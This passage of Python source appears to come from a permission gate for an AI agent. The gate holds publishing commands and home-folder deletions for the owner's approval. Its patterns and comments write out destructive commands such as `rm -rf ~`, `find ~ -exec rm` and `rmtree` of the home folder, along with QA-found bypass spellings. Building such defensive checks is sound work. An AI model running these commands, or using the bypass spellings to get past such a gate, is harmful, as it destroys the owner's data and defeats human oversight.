        deleting = bool(naming) and all(
            deletes_files(program_of(rest[0]), list(rest[1:])) for rest in naming
        )
        reason = CREDENTIALS_DELETED if deleting else GIT_CREDENTIALS
        part = pattern_left(command, cwd)
        return refused_for(reason, part) if part else reason
    return credential_paths(home_read(command, commands), command)


def never_reason(command: str) -> str | None:
    """The never tier's word on a command line alone (tools.risky: one the Router writes for a
    worker): the floor's reading of it, when it is one of NEVER_REASONS; of a line that may push
    or run git's aliases, only what it reads without asking git (credentials_reason). None for
    one it can't read: the floor refuses that as it runs."""
    if len(command) > MOST_LINE:
        return None
    request = SimpleNamespace(kind="shell", full_command_text=command)
    unquoted = squashed(command)
    try:
        if re.search(r"\bgit\b", unquoted) and (may_push(command) or may_alias(unquoted)):
            return credentials_reason(command, line_commands(command))
        # (In no folder: gh's repository there is not asked of git, remotes_of.)
        reason = floor_line(command, "", frozenset(), request)
    except (TooComplexError, ValueError, IndexError):
        return None
    return reason if reason in NEVER_REASONS else None


# 0.1.77 (the owner's calls): publishing as the owner, and deleting the home folder, wait for
# their OK on a card in every mode (owner_cards, read by floor_line: an OK lets that line run).
# Publishing (published): a package or an image put out on a registry whose account is the
# owner's, or what is out changed (unpublished, deprecated, yanked, its tags or its owners), by
# the tools' own commands, read past a package runner (`npx`, `pnpm dlx`, `uvx`, `uv run`,
# `python -m`…); a dry run of a tool that has one (DRY_RUNS) runs. A package's own script (`npm
# run release`, `make publish`) is not read, as any script.
PUBLISHING = "publishing a package or an image as the owner (`{what}`)"
REPUBLISHING = "changing a published package as the owner (`{what}`)"
# A package runner (as program_of names it), the words it takes before the tool it runs (none:
# `npx semantic-release`; `pnpm dlx`, `uv tool run`), and the options runners take a value with.
PACKAGE_RUNNERS: dict[str, tuple[tuple[str, ...], ...]] = {
    "npx": ((),), "pnpx": ((),), "bunx": ((),), "uvx": ((),), "corepack": ((),),
    "npm": (("exec",), ("x",)), "pnpm": (("dlx",), ("exec",)), "yarn": (("dlx",), ("exec",)),
    "bun": (("x",),), "uv": (("run",), ("tool", "run")), "pipx": (("run",),),
    "poetry": (("run",),), "pdm": (("run",),), "pipenv": (("run",),), "rye": (("run",),),
    "hatch": (("run",),), "bundle": (("exec",),),
}  # fmt: skip
RUNNER_VALUED = frozenset({"-p", "--package", "--from", "--with", "--spec", "--python", "-w",
                           "--workspace", "--filter", "-F", "-C", "--dir", "--cwd", "--project",
                           "--directory", "--env-file", "--extra", "--group", "--index",
                           "--registry", "--prefix"})  # fmt: skip
PYTHONS = re.compile(r"python(?:\d+(?:\.\d+)*)?|py|pypy\d*")
# npm's kind (npm, pnpm, yarn, bun): its options that take a value, and its commands that change
# what is published (with the words after them that do; none: any).
NPM_LIKE = frozenset({"npm", "pnpm", "yarn", "bun"})
# npm's commands that publish or change what is published, by the shortest start npm takes as one.
NPM_ABBREVIATED = (("publish", 2), ("unpublish", 3))
NPM_VALUED = frozenset({"--registry", "-w", "--workspace", "--prefix", "-C", "--dir", "--filter",
                        "-F", "--userconfig", "--cache", "--loglevel", "--tag", "--access",
                        "--otp", "--cwd", "--scope"})  # fmt: skip
PACKAGE_CHANGES: dict[str, frozenset[str]] = {
    "unpublish": frozenset(), "deprecate": frozenset(), "undeprecate": frozenset(),
    **dict.fromkeys(("dist-tag", "dist-tags", "tag"), frozenset({"add", "rm", "remove", "set"})),
    **dict.fromkeys(("owner", "author"), frozenset({"add", "rm", "remove"})),
    "access": frozenset({"grant", "revoke", "set", "public", "restricted", "2fa-required",
                         "2fa-not-required"}),
}  # fmt: skip
# Other tools: the command that publishes (its first word past options), that changes what is
# out, the options before it that take a value; tools that publish whatever their words.
PUBLISH_VERBS: dict[str, frozenset[str]] = {
    "cargo": frozenset({"publish"}), "gem": frozenset({"push", "release"}),
    "twine": frozenset({"upload", "register"}), "uv": frozenset({"publish"}),
    **dict.fromkeys(("poetry", "hatch", "flit", "pdm", "rye", "deno", "jsr", "vsce", "ovsx",
                     "changeset", "lerna"), frozenset({"publish"})),
    "helm": frozenset({"push", "cm-push"}), "nuget": frozenset({"push"}),
    "anaconda": frozenset({"upload"}), "mix": frozenset({"hex.publish"}),
    "docker-compose": frozenset({"push"}), "buildah": frozenset({"push"}),
    "maturin": frozenset({"publish", "upload"}), "wasm-pack": frozenset({"publish"}),
    "lein": frozenset({"deploy"}), "crane": frozenset({"push", "copy", "cp", "append"}),
    "oras": frozenset({"push", "attach", "copy", "cp"}),
    "snapcraft": frozenset({"upload", "push", "release"}), "stack": frozenset({"upload"}),
    "luarocks": frozenset({"upload"}),
}  # fmt: skip
CHANGE_VERBS: dict[str, frozenset[str]] = {
    "cargo": frozenset({"yank"}), "gem": frozenset({"yank"}), "vsce": frozenset({"unpublish"}),
    "mix": frozenset({"hex.retire"}),
}  # fmt: skip
OWNERS_CHANGED = frozenset({"-a", "--add", "-r", "--remove"})
TOOL_OPTIONS_VALUED = frozenset({"--file", "--profile", "--env-file", "--project-name",
                                 "--project-directory", "--directory", "--project",
                                 "--tlscacert", "--tlscert", "--tlskey",
                                 "-Z", "--config", "-C", "--color", "--manifest-path",
                                 "--registry", "--index", "--token", "-H", "--host",
                                 "--context", "-c", "-l", "--log-level", "--url",
                                 "--connection", "-f", "--parallelism", "-p", "--timeout",
                                 "--kube-context", "--namespace"})  # fmt: skip
# Valued options of one tool alone, before its verb (QA's P-2: `hatch -e release publish`,
# `poetry -P pkg publish`; helm's and nerdctl's namespace, `-n prod`); another's `-e` or `-n`
# may take none (poetry's `-n`, `--no-interaction`, and uv's, `--no-cache`: `poetry -n publish`).
TOOL_OWN_VALUED: dict[str, frozenset[str]] = {
    "hatch": frozenset({"-e", "--env"}), "poetry": frozenset({"-P"}),
    "helm": frozenset({"-n"}), "nerdctl": frozenset({"-n"}),
}  # fmt: skip
PUBLISH_PAIRS = frozenset({("dotnet", "nuget", "push"), ("pod", "trunk", "push"),
                           ("pod", "repo", "push"), ("swift", "package-registry", "publish"),
                           ("buildah", "manifest", "push"), ("dart", "pub", "publish"),
                           ("flutter", "pub", "publish"), ("cargo", "workspaces", "publish"),
                           ("cargo", "ws", "publish")})  # fmt: skip
# Tools that publish only given a switch (without it, a dry run: `cargo release`, `rush publish`).
PUBLISH_SWITCHED = {("cargo", "release"): frozenset({"--execute", "-x"}),
                    ("rush", "publish"): frozenset({"--publish", "-p"}),
                    ("cabal", "upload"): frozenset({"--publish"})}  # fmt: skip
KO_LOCAL = frozenset({"--local", "-L", "--push=false"})
RELEASE_TOOLS = frozenset({"semantic-release", "release-it"})
CONTAINER_TOOLS = frozenset({"docker", "podman", "nerdctl", "finch"})
REGISTRY_OUTPUT = re.compile(
    r"(?:^|[\s,=])(?:type=registry|push=(?:true|t|1))(?:[\s,]|$)", re.IGNORECASE
)
TRUE_SWITCH = frozenset({"true", "t", "1"})  # (pflag's ParseBool, as BuildKit reads `--push=`.)
MVN_VALUED = frozenset({"-P", "--activate-profiles", "-pl", "--projects", "-f", "--file", "-s",
                        "--settings", "-gs", "--global-settings", "-t", "--toolchains", "-T",
                        "--threads", "-rf", "--resume-from", "-l", "--log-file", "-b",
                        "--builder"})  # fmt: skip
GRADLE_VALUED = frozenset({"-x", "--exclude-task", "-p", "--project-dir", "-b", "--build-file",
                           "-c", "--settings-file", "-g", "--gradle-user-home", "-I",
                           "--init-script", "--include-build", "--console", "--warning-mode",
                           "-M", "--priority"})  # fmt: skip
# A tool's switch for a dry run, read before any `--` and on as the tool reads it (dry_run): where a
# tool has none, a word it doesn't know stops it before it publishes.
DRY_RUNS: dict[str, frozenset[str]] = {
    **dict.fromkeys(("npm", "pnpm", "bun", "cargo", "poetry", "uv", "mix", "deno", "jsr"),
                    frozenset({"--dry-run"})),
    **dict.fromkeys(("dart", "flutter"), frozenset({"--dry-run", "-n"})),
    **dict.fromkeys(("semantic-release", "release-it", "nx"), frozenset({"--dry-run", "-d"})),
    "np": frozenset({"--preview"}),
}  # fmt: skip


DRY_ON = frozenset({"true", "1"})
NX_SKIPS = frozenset({"--skip-publish"})
BOOLEAN_WORDS = frozenset({"true", "false", "1", "0", "yes", "no", "on", "off", "y", "n"})


def runs_tool(words: Sequence[str]) -> list[str]:
    """A command's words from the tool it runs: past package runners (PACKAGE_RUNNERS, with
    their options) and `python -m`, MOST_NESTED of them."""
    words = list(words)
    for _ in range(MOST_NESTED):
        if not words:
            break
        name = program_of(words[0])
        if PYTHONS.fullmatch(name):
            at = 1
            while at < len(words) and words[at][:1] == "-" and words[at][:2] not in {"-m", "-c"}:
                at += 1 + (words[at] in {"-W", "-X"})
            if at >= len(words) or words[at][:2] != "-m":
                break
            module = words[at][2:] or (words[at + 1] if at + 1 < len(words) else "")
            words = [module, *words[at + (1 if words[at][2:] else 2) :]]
            continue
        if name == "node" and len(words) > 1 and program_of(words[1]) in {"npm-cli.js", "npm"}:
            words = ["npm", *words[2:]]  # (npm's own script, run by node: QA's L-1.)
            continue
        forms = PACKAGE_RUNNERS.get(name)
        if forms is None:
            break
        at = runner_options(words, 1)
        form = next((form for form in forms if tuple(words[at : at + len(form)]) == form), None)
        if form is None:
            break
        at = runner_options(words, at + len(form))
        words = words[at + (words[at : at + 1] == ["--"]) :]
    return words


def runner_options(words: Sequence[str], at: int) -> int:
    """Where a package runner's options (RUNNER_VALUED with their values) end, from `at`."""
    while at < len(words) and words[at][:1] == "-" and words[at] != "--":
        at += 1 + ("=" not in words[at] and words[at] in RUNNER_VALUED)
    return at


def leading_words(args: Sequence[str], valued: frozenset[str], count: int) -> list[str]:
    """A command's first `count` words that aren't its options (a toolchain, `+nightly`, too) or
    their values (`valued`), past a `--` too."""
    found: list[str] = []
    at = 0
    while at < len(args) and len(found) < count:
        word = args[at]
        at += 1
        if word == "--":
            found.extend(args[at : at + count - len(found)])
            break
        if word[:1] in {"-", "+"} and len(word) > 1:
            at += "=" not in word and word in valued
            continue
        found.append(word)
    return found


def tool_name(word: str) -> str:
    """A tool's name as a runner or the shell finds it: past its folder and its version
    (`semantic-release@24`), a scoped package by its command (`@vscode/vsce`: vsce,
    `@changesets/cli`: changeset), a wrapper by its tool's (`./gradlew`: gradle)."""
    if word.lower().startswith("@changesets/cli"):
        return "changeset"
    name = program_of(word)
    name = name.split("@", 1)[0] or name
    return {"gradlew": "gradle", "mvnw": "mvn"}.get(name, name)


def published(rest: Sequence[str]) -> str | None:
    """Why a command (its words past its wrappers) waits for the owner's OK as publishing as
    them (PUBLISHING, REPUBLISHING: publishing), or None; a dry run (DRY_RUNS) runs."""
    words = runs_tool(rest)
    if not words or asks_help(words[1:]):
        return None  # (Its help: QA's L-6.)
    tool, args = tool_name(words[0]), list(words[1:])
    found = publishing(tool, args)
    if found is None:
        return None
    what, changes = found
    if not changes and dry_run(tool, args):
        return None
    return (REPUBLISHING if changes else PUBLISHING).format(what=what)


def switch_values_dropped(args: Sequence[str], switches: frozenset[str]) -> list[str]:
    """A tool's words without the value a switch of `switches` is given as the next word
    (`--dry-run false`), so that its commands are read as the tool reads them."""
    dropped: list[str] = []
    for at, word in enumerate(args):
        if at and args[at - 1] in switches and word.lower() in BOOLEAN_WORDS:
            continue
        dropped.append(word)
    return dropped


def asks_help(args: Sequence[str]) -> bool:
    """Whether a tool's words ask for its help: `--help` or `-h` as an option of its own, before
    any `--` and not right after an option that may take it as its value (QA's N-2 on 201f7d9f:
    `--label -h`, as pflag reads it, is a label)."""
    for at, word in enumerate(args):
        if word == "--":
            return False
        if word in {"--help", "-h"} and not (
            at and args[at - 1][:1] == "-" and "=" not in args[at - 1]
        ):
            return True
    return False


def dry_run(tool: str, args: Sequence[str]) -> bool:
    """Whether a tool's publishing only shows what it would do: its dry run's switch (DRY_RUNS)
    given before any `--`, on as the tool reads it: alone, `=true` or `=1`, or followed by
    `true` or `1`; another value (`--dry-run false`: npm's, pnpm's and yargs' read the word
    after a switch as its value: QA's P-1 on 2c2d8297) or `--no-dry-run` turns it off, and the
    last one given wins."""
    return switched_on(args, DRY_RUNS.get(tool, frozenset()), "--no-dry-run")


def switched_on(args: Sequence[str], switches: frozenset[str], off: str) -> bool:
    """Whether a switch (`switches`; `off` turns it off) is on as npm's and yargs' read it, given
    before any `--`: alone, `=true` or `=1`, or followed by `true` or `1`; the last one given
    wins (dry_run's)."""
    given = list(args[: list(args).index("--")]) if "--" in args else list(args)
    on = False
    for at, word in enumerate(given):
        name, equals, value = word.partition("=")
        if name == off:
            on = False
        elif name in switches and equals:
            on = value.lower() in DRY_ON
        elif name in switches:
            after = given[at + 1].lower() if at + 1 < len(given) else ""
            on = after in DRY_ON or after not in BOOLEAN_WORDS
    return on


def pflag_on(args: Sequence[str], switch: str) -> bool:
    """Whether a Go tool's switch (pflag's: its value only after `=`, PFLAG_TRUE as
    strconv.ParseBool reads it, never the next word) is on, given before any `--`, the last one
    given winning."""
    on = False
    for word in args:
        if word == "--":
            break
        if word == switch:
            on = True
        elif word.startswith(switch + "="):
            on = word[len(switch) + 1 :] in PFLAG_TRUE
    return on


def publishing(tool: str, args: list[str]) -> tuple[str, bool] | None:
    """What a tool's command publishes, as its card names it (`npm publish`), and whether it
    changes what is out (an unpublish, a yank…); None for any other."""
    if tool in NPM_LIKE:
        first = leading_words(args, NPM_VALUED, 3)
        if tool == "npm" and first:  # (npm takes a command's unique start: `npm pub`.)
            first[0] = next((c for c, least in NPM_ABBREVIATED if c.startswith(first[0])
                             and len(first[0]) >= least), first[0])  # fmt: skip
        if first[:1] == ["publish"]:
            return f"{tool} publish", False
        if tool == "yarn" and first[:1] == ["workspace"] and len(first) > 1:
            return publishing("yarn", args[args.index(first[1]) + 1 :])  # (One workspace's.)
        if tool == "yarn" and first[:2] == ["workspaces", "foreach"]:
            at = next((i for i, w in enumerate(args) if w == "npm"), -1)
            if at >= 0 and args[at + 1 : at + 2] == ["publish"]:
                return "yarn workspaces foreach npm publish", False
        if tool == "yarn" and first[:2] == ["npm", "publish"]:
            return "yarn npm publish", False
        if tool == "yarn" and first[:2] == ["npm", "tag"] and first[2:3] in (["add"], ["remove"]):
            return f"yarn npm tag {first[2]}", True
        changes = PACKAGE_CHANGES.get(first[0]) if first else None
        if changes is not None and (not changes or (len(first) > 1 and first[1] in changes)):
            return " ".join([tool, *first[: 1 + bool(changes)]]), True
        return None
    if tool in RELEASE_TOOLS:
        return tool, False
    if PYTHONS.fullmatch(tool) and args[:1] == ["setup.py"] and {"upload", "register"} & set(args):
        return "setup.py upload", False
    if tool == "rake" and any(t == "release" or t.startswith("release:") for t in args):
        return "rake release", False
    if tool == "sbt" and any(sbt_publishes(word) for word in args):
        return "sbt publish", False
    if tool == "ko" and args[:1] and args[0] in KO_PUSHES and not KO_LOCAL & set(args):
        return f"ko {args[0]}", False
    if tool == "np":
        return "np", False  # (`--preview`: a dry run, DRY_RUNS.)
    if tool in CONTAINER_TOOLS:
        return container_pushes(tool, args)
    if tool in {"mvn", "gradle"}:
        tasks = leading_words(args, MVN_VALUED if tool == "mvn" else GRADLE_VALUED, len(args))
        if tool == "mvn" and any(
            task.split(":", 1)[0] == "deploy" or task in {"release:perform", "jib:build"}
            for task in tasks
        ):
            return "mvn deploy", False
        if tool == "gradle" and any(
            task.rsplit(":", 1)[-1].startswith("publish") and not task.endswith("ToMavenLocal")
            for task in tasks
        ):
            return "gradle publish", False
        if tool == "gradle" and any(task.rsplit(":", 1)[-1] == "jib" for task in tasks):
            return "gradle jib", False  # (Jib's task pushes the image, as `mvn jib:build`.)
        return None
    first = leading_words(args, TOOL_OPTIONS_VALUED | TOOL_OWN_VALUED.get(tool, frozenset()), 2)
    verb = first[0] if first else ""
    if tool == "goreleaser":  # (`--skip=publish`, `--skip publish`, `--skip-publish`: none;
        # `--skip-publish=false` is one, QA's P-1R on 201f7d9f.)
        skips = [after for word, after in itertools.pairwise(args) if word == "--skip"]
        skips += [word for word in args if word.startswith("--skip=")]
        if (
            verb in {"", "release", "r"}
            and "--snapshot" not in args
            and "publish" not in str(skips)
            and not pflag_on(args, "--skip-publish")
        ):
            return "goreleaser release", False
        return None
    if tool == "nx":  # (Its subcommand past its switches and their values: QA's P-1R.)
        dropped = switch_values_dropped(args, DRY_RUNS["nx"] | NX_SKIPS)
        first = leading_words(dropped, TOOL_OPTIONS_VALUED, 2)
    if tool == "nx" and first[:1] == ["release"] and first[1:2] in ([], ["publish"]):
        skipped = switched_on(args, NX_SKIPS, "--no-skip-publish")
        return None if skipped else ("nx release", False)
    if (tool, *first[:2]) in PUBLISH_PAIRS:
        return " ".join((tool, *first[:2])), False
    if (switched := PUBLISH_SWITCHED.get((tool, verb))) is not None:
        return (f"{tool} {verb}", False) if switched & set(args) else None
    if tool == "skopeo" and verb == "copy":  # (Its destination: the second word past options.)
        places = leading_words(args[args.index("copy") + 1 :], SKOPEO_VALUED, 2)
        if places[1:2] and places[1].startswith("docker://"):
            return "skopeo copy", False
    if verb in PUBLISH_VERBS.get(tool, ()):
        return f"{tool} {verb}", False
    if verb in CHANGE_VERBS.get(tool, ()) or (
        tool in {"cargo", "gem"} and verb == "owner" and OWNERS_CHANGED & set(args)
    ):
        return f"{tool} {verb}", True
    return None


KO_PUSHES = frozenset({"build", "publish", "resolve", "apply", "create"})
SKOPEO_VALUED = frozenset({"--retry-times", "--retry-delay", "--dest-creds", "--src-creds",
                           "--authfile", "--src-authfile", "--dest-authfile", "--format", "-f",
                           "--sign-by", "--dest-cert-dir", "--src-cert-dir", "--multi-arch",
                           "--additional-tag", "--image-parallel-copies",
                           "--dest-compress-format", "--encryption-key",
                           "--decryption-key"})  # fmt: skip


def sbt_publishes(word: str) -> bool:
    """Whether a word of sbt's runs a publish task (`publish`, `+publishSigned`, `core/publish`,
    in a command string too: `"clean; publish"`), but those that publish locally."""
    for task in re.split(r"[;\s]+", word):
        name = task.lstrip("+").rsplit("/", 1)[-1]
        if name.startswith("publish") and not name.startswith(("publishLocal", "publishM2")):
            return True
    return False


def container_pushes(tool: str, args: list[str]) -> tuple[str, bool] | None:
    """What a container tool's command puts on a registry (`docker push`, `image push`,
    `manifest push`, `compose push`, `buildx imagetools create`, a build given `--push` or a
    registry's output), as its card names it; None for any other."""
    first = leading_words(args, TOOL_OPTIONS_VALUED | TOOL_OWN_VALUED.get(tool, frozenset()), 3)
    if first[:1] == ["push"]:
        return f"{tool} push", False
    if first[:2] in (["image", "push"], ["manifest", "push"], ["compose", "push"]):
        return f"{tool} {first[0]} push", False
    if first[:3] == ["buildx", "imagetools", "create"]:
        return f"{tool} buildx imagetools create", False
    builds = first[:1] in (["build"], ["buildx"], ["compose"]) or first[:2] in (
        ["image", "build"], ["builder", "build"],
    )  # fmt: skip
    pushed = any(
        word == "--push" or (word.startswith("--push=") and word[7:].lower() in TRUE_SWITCH)
        for word in args
    )
    if builds and (pushed or REGISTRY_OUTPUT.search(" ".join(args))):
        named = (
            " ".join(first[:2])
            if first[0] in {"buildx", "compose", "image", "builder"}
            else first[0]
        )
        return f"{tool} {named} --push", False
    return None


# Deleting the home folder (home_deleted): `rm` of it, `find` of it with `-delete`, Python's
# `rmtree` of it in `-c` code; of the home folder, one above it (`/`, `/Users`), or everything at
# the top of one (`~/*`, `/*`: home_or_above), however the line writes it (path_reached: `~`,
# `$HOME`, its path, `..`; `${HOME:?}`, `~<its owner>` too) and where a `cd` took the line. A
# folder in it runs as before. What names its dotfiles (`rm -rf ~/.*`) or hands it whole to another
# program (`find ~ -exec rm`, `| xargs rm`, `rsync --delete … ~/`) is refused before, as reaching
# the owner's credentials (credential_paths), with no card.
HOME_DELETED = "deleting the home folder or everything in it (`{what}`)"
# What a word needs to reach above the folder it is read from (home_deleted): a path's separator,
# the home folder by name, a word the shell makes.
HOME_REACH = re.compile(r"[/~$\x00\x01\x02]")
# (Their names in any case, as macOS runs them and home_deleted reads them, program_of: `RM -rf ~`
# ran unasked, QA's E-5 on 0.1.81 RC3.)
HOME_DELETES = re.compile(r"(?<![\w.-])(?:rm|find)(?![\w.-])|rmtree", re.IGNORECASE)
HOME_SPELLED = re.compile(r"\$\{HOME(?::?[-?=][^}]{0,256}|%%?/)?\}")
FIND_LEADING = frozenset({"-H", "-L", "-P", "-E", "-X", "-d", "-s", "-x"})
# Everything at the top of a folder: a pattern of nothing but wildcards and dots (`*`, `.*`,
# `.[!.]*`, `.??*`), not one that names (`Doc*`, `*.log`).
EVERYTHING = re.compile(r"(?=.*[*?\[])(?:[.*?]|\[!?\]?[^\]]*+\])++")
# Python's `rmtree(…)`, what it is given (to its `,` or its `)`, a call or two in it), and the
# home folder as Python's code writes it (a call of str(), Path(), os.fspath() around it too).
RMTREE_GIVEN = re.compile(r"rmtree\(\s*+((?:[^(),]++|\((?:[^()]++|\([^()]*+\))*+\))*+)")
HOME_IN_PYTHON = re.compile(
    r"(?:os\.path\.)?expanduser\(\s*(['\"])~/?\1\s*\)|(?:pathlib\.)?Path\.home\(\s*\)"
    r"|(?:pathlib\.)?Path\(\s*(['\"])~/?\2\s*\)\.expanduser\(\s*\)"
    r"|os\.environ\[\s*(['\"])HOME\3\s*\]|os\.(?:environ\.get|getenv)\(\s*(['\"])HOME\4\s*\)"
)
PYTHON_WRAPPED = re.compile(r"(?:(?:str|os\.fspath|(?:pathlib\.)?Path)\s*\(\s*)*\x01[\s)]*")
PYTHON_STRING = re.compile(r"(['\"])([^'\"\\]*)\1")


def owner_cards(command: str, cwd: str) -> str | None:
    """What of a line waits for the owner's OK in every mode, as its card says (published,
    home_deleted), or None (`gated`: once they gave it, None)."""
    try:
        commands = line_commands(command)
    except TooComplexError:
        return None  # (floor_unread refuses it.)
    for _, rest in commands:
        if rest and (reason := published(rest)):
            return gated(reason)
    if reason := home_deleted(command, cwd):
        return gated(reason)
    return None


# The home folder by its other names, as the shell finds them (QA's H-1 on 0.1.81 RC5, its
# examples in RC6 and RC7): the folder a line is in (`$PWD`, `$(pwd)`, `~+`, `~0`), the one it was
# in before (`$OLDPWD`, `~-`), the directory stack's (`~1`, `~-1`), each where the line's `cd`,
# `pushd` and `popd` took it (one it doesn't know, the folder it started in had before it: taken
# for the home folder, fail-closed); `~USER` in any case (home_named); the value a line gives a
# variable (`X=~; rm -rf "$X"`, `for d in ~`); `${HOME…}` made otherwise than HOME_SPELLED reads
# (`${HOME%/*}`: taken for the folder above it); a substitution whose code names the home folder
# (`$(echo ~)`, `$(cd ~ && pwd)`).
PWD_SAID = re.compile(
    r"\$\(\s*(?:/bin/)?pwd(?:\s+-[LP]+)*\s*\)|`\s*(?:/bin/)?pwd(?:\s+-[LP]+)*\s*`"
)
HOME_MADE = re.compile(r"\$\{HOME(?=[^A-Za-z0-9_}])[^}]{0,256}\}")
NAME_BRACED = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*)\}(?![A-Za-z0-9_])")
PLACE_NAMED = re.compile(r"(?:~([+-]?)(\d*)|\$(PWD|OLDPWD))(?=/|$)")
MOST_STACK = 64  # (Folders a line's `pushd` keeps on the stack, read at most.)


def home_deleted(command: str, cwd: str) -> str | None:
    """What of a line deletes the home folder, one above it or everything at the top of one
    (home_or_above), as its card says (HOME_DELETED), or None; however the line names it
    (path_reached; Walk: PLACE_NAMED, owners_home, its variables, HOME_MADE)."""
    if not HOME_DELETES.search(command) and (
        command.isascii() or not HOME_DELETES.search(folded(command))
    ):
        return None  # (Named so as the file system finds it too: `ﬁnd ~ -delete`, folded.)
    text = HOME_SPELLED.sub("$HOME", command) if "${HOME" in command else command
    if "${" in text:
        text = NAME_BRACED.sub(r"$\1", HOME_MADE.sub("$HOME/..", text))
    if "pwd" in text:
        text = PWD_SAID.sub("$PWD", text)
    try:
        commands = home_read(text, line_commands(text))
    except TooComplexError:
        return None
    home = Path.home()
    places = Walk(path_reached(cwd, None) if cwd.startswith("/") else None, home)
    made: list[bool] = []  # (Whether a substitution of the line names the home folder: once.)
    room = [LINE_FORMS]
    # (A word read from this folder with so much room left, none of its forms reaching the home
    # folder: the room it left. Read again so, it reaches none again: 0.1.79, `x/../{a,b}` read
    # each time.)
    read: dict[tuple[str, int], int] = {}
    for words, rest in commands:
        if places.sets(words, rest):
            continue
        if not rest:
            continue
        name, given = program_of(rest[0]), list(rest[1:])
        if name in {"cd", "pushd", "popd"}:
            places.moves(name, given)
            read.clear()
            continue
        here = places.here
        if PYTHONS.fullmatch(name) and python_deletes_home(given, here, home):
            return HOME_DELETED.format(what="rmtree")
        targets, what = deleted_paths(name, given)
        high = here is None or len(here) <= 2 or home_or_above(here, home)
        for target in targets:
            for word in places.named(target) if HOME_REACH.search(target) else [target]:
                if MADE_UP in word:
                    if not made:
                        made.append(any(names_home(b) for b in without_substitutions(text)[1]))
                    if made[0]:
                        return HOME_DELETED.format(what=what)  # (`rm -rf "$(echo ~)"`.)
                if not high and not HOME_REACH.search(word) and not dots_maybe(word):
                    continue  # (A name in a folder below the home folder: deeper still, S-1.)
                if (key := (word, room[0])) in read:
                    room[0] = read[key]
                    continue
                for form in brace_forms(word, room):
                    if beneath(form, high):
                        continue
                    path = path_reached(form, here)
                    if path is not None and home_or_above(path, home):
                        return HOME_DELETED.format(what=what)
                read[key] = room[0]
    return None


class Walk:
    """Where a line's shell is as home_deleted reads it: the folder it is in (`here`), the one it
    was in before (`before`: OLDPWD), the directory stack its `pushd` made; one it can't tell,
    the home folder (fail-closed: OLDPWD and the stack the line started with, `popd` past what
    it pushed, a stack rotated); and the values the line gave its variables."""

    def __init__(self, here: tuple[str, ...] | None, home: Path) -> None:
        self.here: tuple[str, ...] | None = here
        self.before: tuple[str, ...] | None = ("~",)
        self.stack: list[tuple[str, ...] | None] = []
        self.known: dict[str, list[str]] = {}
        self.home = home

    def sets(self, words: Sequence[str], rest: Sequence[str]) -> bool:
        """Read what a command sets (its variables: assignments, export's, a `for` loop's first
        value), true when that is all it does."""
        if words[:1] == ("for",) and words[2:3] == ("in",):
            self.known[words[1]] = [value for value in words[3:] if len(value) <= MOST_VALUE][
                :MOST_VALUES
            ]
            return True
        program = program_of(rest[0]) if rest else ""
        if rest and program not in {"export", "declare", "typeset", "readonly", "local"}:
            return False
        for name, value in assigned(words if not rest else rest[1:]).items():
            if len(value) <= MOST_VALUE:
                self.known[name] = [value]
            else:
                self.known.pop(name, None)
        return True

    def moves(self, name: str, given: Sequence[str]) -> None:
        """Follow `cd`, `pushd` and `popd`."""
        target = next((word for word in given if not word.startswith("-")), None)
        if name == "popd" or (name == "pushd" and target is None):
            if name == "pushd" and self.stack:  # (`pushd` alone: the top two swapped.)
                self.stack[-1], self.here = self.here, self.stack[-1]
            elif name == "popd" and not given:
                self.before, self.here = self.here, self.stack.pop() if self.stack else ("~",)
            else:
                self.before, self.here, self.stack = self.here, ("~",), []
            return
        if target is None and given and given[0] == "-":
            went = self.before  # (`cd -`.)
        elif target is not None and target[:1] == "+":
            went, self.stack = ("~",), []  # (`pushd +1`: the stack rotated.)
        else:
            went = path_reached(self.named(target or "~")[0], self.here)
        if went is not None and (len(went) > MOST_DEPTH or sum(map(len, went)) > MOST_HERE):
            went = None  # (Too deep to follow, as credential_paths takes it.)
        if name == "pushd" and len(self.stack) < MOST_STACK:
            self.stack.append(self.here)
        self.before, self.here = self.here, went

    def named(self, word: str) -> list[str]:
        """The words a path word is, the home folder's other names read in it: by its owner's
        name in any case (owners_home), each value the line gave a variable in it (MOST_VALUES),
        a folder the line was in written out (PLACE_NAMED)."""
        word = owners_home(word, self.home)
        words = values_put(word, self.known) if "$" in word and self.known else [word]
        return [self.placed(owners_home(each, self.home)) for each in words]

    def placed(self, word: str) -> str:
        """A word with the folder PLACE_NAMED names at its start written out."""
        found = PLACE_NAMED.match(word)
        if found is None:
            return word
        sign, number, variable = found.groups()
        if variable is None and not sign and not number:
            return word  # (`~` itself: path_reached reads it.)
        if variable == "OLDPWD" or (sign == "-" and not number):
            place = self.before
        elif variable == "PWD" or (sign != "-" and number in {"", "0"}):
            place = self.here
        elif sign != "-" and 0 < int(number) <= len(self.stack):
            place = self.stack[-int(number)]
        else:
            place = ("~",)  # (A stack's entry the line didn't put there: fail-closed.)
        return folder_word(place or ("~",)) + word[found.end() :]


def folder_word(place: tuple[str, ...]) -> str:
    """A folder path_reached gave, as a word it reads back (`~/src`, `/tmp`)."""
    if place[0] == "~":
        return "/".join(place) if len(place) > 1 else "~"
    return "/" + "/".join(place[1:])


def names_home(code: str) -> bool:
    """Whether code a substitution runs names the home folder (OWNER_HOME's names, `pwd`): what
    it prints may be its path."""
    lowered = code.lower()
    return OWNER_HOME[1].search(lowered) is not None or "pwd" in lowered


def values_put(word: str, known: dict[str, list[str]]) -> list[str]:
    """A word with each value the line gave each variable in it put in (`$X` with `X=~`, `$d` in
    `for d in /tmp ~`), as paths are read, MOST_VALUES of them at most; one it gave none stays."""
    if len(word) > MOST_VALUE:
        return [word]
    words = [word]
    for name in dict.fromkeys(found[1] or found[2] for found in VARIABLE.finditer(word)):
        if values := known.get(name):
            use = variable_use(name)
            words = [
                use.sub(lambda _, value=value: value, each) for each in words for value in values
            ]
            words = words[:MOST_VALUES]
    return words


@functools.lru_cache(maxsize=64)
def variable_use(name: str) -> re.Pattern:
    """Where a word uses a variable by its name (`$X`, `${X}`)."""
    return re.compile(rf"\$(?:\{{{re.escape(name)}\}}|{re.escape(name)}(?![A-Za-z0-9_]))")


def beneath(form: str, high: bool) -> bool:
    """Whether a path a line names is surely below the home folder, not read further (S-1): a
    name in a folder below it (`high`: the line's folder is not), or a path from the home folder
    whose first part names a folder in it (`~/src/x`; not `~/..`, `~/.`, `~/*`)."""
    if not high and form not in {".", ".."} and not HOME_REACH.search(form):
        return True
    if not form.startswith("~/") or ".." in form or "$" in form:
        return False
    first = form[2:].lstrip("/").split("/", 1)[0]
    return first not in {"", "."} and not EVERYTHING.fullmatch(first)


def dots_maybe(word: str) -> bool:
